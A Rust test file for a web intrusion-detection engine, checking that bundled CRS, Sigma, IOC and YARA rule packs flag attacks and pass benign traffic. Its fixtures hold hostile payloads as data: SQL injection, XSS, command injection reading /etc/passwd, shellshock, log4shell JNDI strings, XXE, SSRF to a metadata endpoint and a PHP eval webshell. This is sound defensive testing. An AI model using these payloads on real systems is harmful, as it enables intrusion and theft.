use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr};

use crate::config::{CrsConfig, SigmaConfig};
use crate::engine::WebEngine;
use crate::http::{HttpRequest, HttpResponse};
use crate::ioc::IocSet;
use crate::packet::FlowKey;
use crate::sigma::SigmaEngine;

fn crs_pack_path() -> String {
    format!("{}/rules/phylax/phylax-web.conf", env!("CARGO_MANIFEST_DIR"))
}

fn owasp_crs_dir() -> String {
    format!("{}/rules/crs", env!("CARGO_MANIFEST_DIR"))
}

fn sigma_dir() -> String {
    format!("{}/rules/sigma", env!("CARGO_MANIFEST_DIR"))
}

fn req(method: &str, uri: &str, headers: &[(&str, &str)], body: &[u8]) -> HttpRequest {
    let (path, query) = match uri.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (uri.to_string(), String::new()),
    };
    let mut headers: Vec<(String, String)> = headers
        .iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
    // Real HTTP/1.1 requests always carry a Host header, and a request with
    // a body carries a Content-Length. The CRS policy rules (920280, 920180)
    // treat their absence as an attack, so the fixtures have to look real.
    if !headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("host")) {
        headers.push(("Host".to_string(), "example.com".to_string()));
    }
    if !body.is_empty() && !headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("content-length")) {
        headers.push(("Content-Length".to_string(), body.len().to_string()));
    }
    HttpRequest {
        method: method.to_string(),
        uri: uri.to_string(),
        path,
        query,
        version: "HTTP/1.1".to_string(),
        headers,
        body: body.to_vec(),
        body_truncated: false,
    }
}

fn flow() -> FlowKey {
    FlowKey {
        src: IpAddr::V4(Ipv4Addr::new(203, 0, 113, 9)),
        dst: IpAddr::V4(Ipv4Addr::new(192, 0, 2, 10)),
        sport: 40000,
        dport: 80,
        proto: 6,
    }
}

fn pack_engine() -> WebEngine {
    let cfg = CrsConfig {
        rule_pack: crs_pack_path(),
        ..Default::default()
    };
    WebEngine::from_config(&cfg).expect("bundled Phylax pack must load")
}

fn owasp_crs_engine() -> WebEngine {
    let cfg = CrsConfig {
        rule_pack: owasp_crs_dir(),
        ..Default::default()
    };
    WebEngine::from_config(&cfg).expect("vendored OWASP CRS must load")
}

#[test]
fn owasp_crs_pack_loads() {
    let engine = owasp_crs_engine();
    assert!(
        engine.rule_count() >= 100,
        "expected the OWASP CRS to load, got {} rules",
        engine.rule_count()
    );
}

#[test]
fn owasp_crs_scores_a_path_traversal() {
    let engine = owasp_crs_engine();
    let r = req("GET", "/../../etc/passwd", &[], b"");
    let v = engine.inspect(&r);
    assert!(
        v.matches.iter().any(|m| m.rule_id == 930100),
        "CRS path traversal rule did not fire: {:?}",
        v.matches
    );
    assert!(v.attack, "score={} threshold={}", v.score, v.threshold);
}

#[test]
fn owasp_crs_keeps_benign_traffic_clean() {
    let engine = owasp_crs_engine();
    let benign: Vec<(&str, HttpRequest)> = vec![
        ("plain page", req("GET", "/index.html?q=hello+world", &[("User-Agent", "Mozilla/5.0")], b"")),
        ("rest json", req("POST", "/api/users", &[("Content-Type", "application/json")], b"{\"name\":\"alice\",\"age\":30}")),
        ("paging", req("GET", "/orders?sort=asc&page=2&limit=50", &[], b"")),
    ];
    for (name, r) in &benign {
        let v = engine.inspect(r);
        assert!(
            !v.attack,
            "benign '{}' false positive: score={} matches={:?}",
            name, v.score, v.matches
        );
    }
}

#[test]
fn crs_pack_loads() {
    let engine = pack_engine();
    assert!(
        engine.rule_count() >= 30,
        "expected wide pack, got {} rules",
        engine.rule_count()
    );
}

#[test]
fn crs_pack_detects_wide_attack_range() {
    let engine = pack_engine();
    let cases: Vec<(&str, HttpRequest)> = vec![
        (
            "sqli tautology",
            req("GET", "/item?id=1'%20OR%20'1'='1", &[], b""),
        ),
        (
            "sqli union select",
            req("GET", "/item?id=1%20union%20select%201,2,3", &[], b""),
        ),
        ("sqli time-based", req("GET", "/item?id=1%20and%20sleep(5)", &[], b"")),
        (
            "sqli stacked",
            req("GET", "/item?id=1;drop%20table%20users", &[], b""),
        ),
        (
            "xss script",
            req("GET", "/search?q=<script>alert(1)</script>", &[], b""),
        ),
        (
            "xss event handler",
            req("GET", "/p?bio=<img%20src=x%20onerror=alert(1)>", &[], b""),
        ),
        ("path traversal", req("GET", "/../../etc/passwd", &[], b"")),
        (
            "php filter wrapper",
            req("GET", "/x?f=php://filter/convert.base64-encode/resource=index", &[], b""),
        ),
        (
            "command injection",
            req("GET", "/ping?host=127.0.0.1;cat%20/etc/passwd", &[], b""),
        ),
        (
            "shellshock",
            req("GET", "/", &[("User-Agent", "() { :;}; /bin/bash")], b""),
        ),
        (
            "log4shell",
            req("GET", "/", &[("User-Agent", "${jndi:ldap://x/a}")], b""),
        ),
        (
            "ssti",
            req("POST", "/tpl", &[("Content-Type", "application/json")], b"{\"tpl\":\"{{config.__class__.__mro__}}\"}"),
        ),
        (
            "xxe",
            req("POST", "/xml", &[("Content-Type", "application/xml")], b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>"),
        ),
        (
            "ssrf metadata",
            req("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/", &[], b""),
        ),
        (
            "webshell upload",
            req("POST", "/upload", &[("Content-Type", "multipart/form-data; boundary=B")], b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php\"\r\n\r\n<?php eval($_POST['x']); ?>\r\n--B--\r\n"),
        ),
        (
            "scanner user-agent",
            req("GET", "/", &[("User-Agent", "sqlmap/1.7")], b""),
        ),
        (
            "vulnerable endpoint probe",
            req("GET", "/actuator/env", &[], b""),
        ),
        (
            "deserialization",
            req("POST", "/api", &[("Content-Type", "application/octet-stream")], b"rO0ABXQABHRlc3Q="),
        ),
        (
            "jwt none",
            req("POST", "/api", &[("Content-Type", "application/json")], b"{\"alg\":\"none\"}"),
        ),
        (
            "crlf injection",
            req("GET", "/go?next=%0d%0aSet-Cookie:%20a=1", &[], b""),
        ),
    ];
    for (name, r) in &cases {
        let v = engine.inspect(r);
        assert!(
            v.attack,
            "pack missed attack '{}': score={} matches={:?}",
            name, v.score, v.matches
        );
    }
}

#[test]
fn crs_pack_keeps_benign_traffic_clean() {
    let engine = pack_engine();
    let benign: Vec<(&str, HttpRequest)> = vec![
        ("plain page", req("GET", "/index.html?q=hello+world", &[("User-Agent", "Mozilla/5.0")], b"")),
        ("rest json", req("POST", "/api/users", &[("Content-Type", "application/json")], b"{\"name\":\"alice\",\"age\":30}")),
        ("form post", req("POST", "/comment", &[("Content-Type", "application/x-www-form-urlencoded")], b"title=hello&body=nice+site")),
        ("image", req("GET", "/images/logo.png", &[("User-Agent", "curl/8.0")], b"")),
        ("paging", req("GET", "/orders?sort=asc&page=2&limit=50", &[], b"")),
    ];
    for (name, r) in &benign {
        let v = engine.inspect(r);
        assert!(
            !v.attack,
            "benign '{}' false positive: score={} matches={:?}",
            name, v.score, v.matches
        );
    }
}

#[test]
fn crs_pack_detects_outbound_leaks() {
    let engine = pack_engine();
    let r = req("GET", "/", &[], b"");
    let leak = HttpResponse {
        version: "HTTP/1.1".to_string(),
        status: 500,
        reason: "Internal Server Error".to_string(),
        headers: vec![],
        body: b"Fatal error: PDOException: SQLSTATE[42000]: Syntax error".to_vec(),
        body_truncated: false,
    };
    let v = engine.inspect_response(&r, &leak);
    assert!(v.attack, "outbound SQL error missed: {:?}", v.matches);

    let key_leak = HttpResponse {
        version: "HTTP/1.1".to_string(),
        status: 200,
        reason: "OK".to_string(),
        headers: vec![],
        body: b"-----BEGIN RSA PRIVATE KEY-----\nMIIE...".to_vec(),
        body_truncated: false,
    };
    assert!(engine.inspect_response(&r, &key_leak).attack);

    let clean = HttpResponse {
        version: "HTTP/1.1".to_string(),
        status: 200,
        reason: "OK".to_string(),
        headers: vec![("Content-Type".to_string(), "text/html".to_string())],
        body: b"<html><body>hello world</body></html>".to_vec(),
        body_truncated: false,
    };
    assert!(!engine.inspect_response(&r, &clean).attack);
}

fn sigma_engine() -> SigmaEngine {
    let cfg = SigmaConfig {
        enabled: true,
        rules_dir: sigma_dir(),
        per_rule_rate_limit_per_min: 0,
        max_state_entries: 20_000,
    };
    SigmaEngine::from_config(&cfg).expect("bundled Sigma pack must load")
}

#[test]
fn sigma_pack_loads_and_detects() {
    let mut eng = sigma_engine();
    assert!(
        eng.rule_count() >= 10,
        "expected Sigma pack >= 10 rules, got {}",
        eng.rule_count()
    );
    let key = flow();

    let cases: Vec<(&str, HttpRequest, Vec<&str>)> = vec![
        (
            "scanner UA",
            req("GET", "/", &[("User-Agent", "sqlmap/1.7")], b""),
            vec!["phylax-sigma-scanner-ua"],
        ),
        (
            "sql injection",
            req("GET", "/item?id=1 union select 1", &[], b""),
            vec!["phylax-sigma-sqli"],
        ),
        (
            "xss",
            req("GET", "/search?q=<script>alert(1)", &[], b""),
            vec!["phylax-sigma-xss"],
        ),
        (
            "traversal",
            req("GET", "/../../etc/passwd", &[], b""),
            vec!["phylax-sigma-traversal"],
        ),
        (
            "log4shell",
            req("GET", "/", &[("User-Agent", "${jndi:ldap://x/a}")], b""),
            vec!["phylax-sigma-log4shell"],
        ),
        (
            "webshell",
            req("POST", "/up", &[], b"<?php eval($_POST['x']); ?>"),
            vec!["phylax-sigma-webshell"],
        ),
        (
            "xxe",
            req("POST", "/xml", &[], b"<!DOCTYPE foo [<!ENTITY a SYSTEM \"file:///x\">]>"),
            vec!["phylax-sigma-xxe"],
        ),
        (
            "ssrf",
            req("GET", "/fetch?url=http://169.254.169.254/", &[], b""),
            vec!["phylax-sigma-ssrf"],
        ),
        (
            "uncommon method",
            req("TRACE", "/", &[], b""),
            vec!["phylax-sigma-method"],
        ),
    ];
    for (name, r, expected) in &cases {
        let ids: Vec<String> = eng.inspect(r, &key).into_iter().map(|m| m.rule_id).collect();
        for want in expected {
            assert!(
                ids.iter().any(|id| id == want),
                "Sigma missed '{}': expected {}, got {:?}",
                name, want, ids
            );
        }
    }

    let mut fields = HashMap::new();
    fields.insert("sni".to_string(), "evil.example".to_string());
    assert!(eng.inspect_fields(&fields).iter().any(|m| m.rule_id == "phylax-sigma-sni"));
    let mut fields = HashMap::new();
    fields.insert("query".to_string(), "abc.tunnel.example".to_string());
    assert!(eng.inspect_fields(&fields).iter().any(|m| m.rule_id == "phylax-sigma-dns"));
    let mut fields = HashMap::new();
    fields.insert("sc-status".to_string(), "500".to_string());
    fields.insert("response_body".to_string(), "SQLSTATE[42000] failure".to_string());
    assert!(eng
        .inspect_fields(&fields)
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-outbound-sqlerror"));
}

#[test]
fn ioc_pack_loads_and_matches() {
    let path = format!("{}/rules/ioc.txt", env!("CARGO_MANIFEST_DIR"));
    let set = IocSet::load(std::path::Path::new(&path)).expect("bundled IOC file must load");
    assert!(set.len() >= 9, "got {} entries", set.len());
    assert!(set.lookup("192.0.2.5".parse().unwrap()).is_some());
    assert!(set.lookup("198.51.100.7".parse().unwrap()).is_some());
    assert!(set.lookup("8.8.8.8".parse().unwrap()).is_none());
    assert!(set.lookup_domain("evil.example").is_some());
    assert!(set.lookup_domain("sub.evil.example").is_some());
    assert!(set.lookup_domain("not-evil.example").is_none());
    assert!(set.lookup_domain("x.bad.example").is_some());
}

#[cfg(feature = "yara")]
#[test]
fn yara_pack_loads_and_scans() {
    use crate::config::YaraConfig;
    use crate::yara::YaraEngine;
    let cfg = YaraConfig {
        enabled: true,
        mode: "escalation_only".to_string(),
        rules_dir: format!("{}/rules/yara", env!("CARGO_MANIFEST_DIR")),
        max_scan_bytes: 131_072,
    };
    let mut eng = YaraEngine::from_config(&cfg).expect("bundled YARA pack must compile");
    assert!(eng.rule_count() >= 6, "got {} rules", eng.rule_count());
    assert!(eng
        .scan(b"<?php eval($_POST['x']); ?>")
        .iter()
        .any(|h| h.rule == "phylax_webshell_php"));
    assert!(eng
        .scan(b"${jndi:ldap://evil/a}")
        .iter()
        .any(|h| h.rule == "phylax_log4shell_jndi"));
    assert!(eng.scan(b"hello world").is_empty());
}
